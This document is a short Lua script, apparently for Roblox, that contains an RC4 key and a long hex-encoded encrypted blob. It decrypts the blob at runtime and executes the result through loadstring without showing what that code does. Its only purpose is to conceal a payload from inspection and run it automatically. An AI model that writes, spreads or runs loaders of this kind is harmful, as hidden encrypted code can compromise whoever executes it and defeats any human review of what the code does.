--[[ ⚓ El Capitan on top ]]
local k="b560ec1e859ce3f945e6852b90ff1d83660144f6536d009cbd48c36e08bbca46"
local d="6254c3531d24f043cad50c88ef09b067096ebba571b0ae290cd9f8ced3a5dfd806a3e0f2646daf63ff24e81d263926fab0136c83114502022ff7731e84ecfda15c6a7467b9897a18a05e1258668904a65766d817c7f8cc7a10135b880158eb57225e1f0e7bb512cee4198ed25185febac6c361cb4c95bc7aae905ff1f786566e8a368e173ffb4d86a6f89bad363ca637245a379dd86f7b67a9d9f7381448587feb31676ced1bda0265c0dfd371f2b556d7738ab02edd79159f7c4bd586ebfde9f827a358e6fcb90b549ef9f4d715d99f441362ca887f54f6acc73ac6a556bb16bf5dddf7c002c0db4516d0a8eba27fdfa07a872c0e8a888e1de91cecbb7e86cb06e02fb6947654900a34ca0e4149b3fc27aad2822912952608186d8ea9f6eeeb13a8c4340a6171e38ebebf5e6b846b3735c93427cecab8904b292cfc0630277ce88b2d35c7bd14aec4e5a3a339fb4f54587cde5980b7bf19bddca85365a7ee3eee7a160be52ba64ff087398bb8805f07d529835eeb48720003320157ca1b3e423e10cc52f1247f46d6a36ddb75f725d7f14f60ef0ca20b65655ace98a2ef5891c8c9ce771f2899f814b08bdcd231ab59b0c06558912baed6aaeb2d37245b822e4fb9ead8fe8710244b8f98aacbf6bbb453a820a73a17a0de097aa9baf83c4e36"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
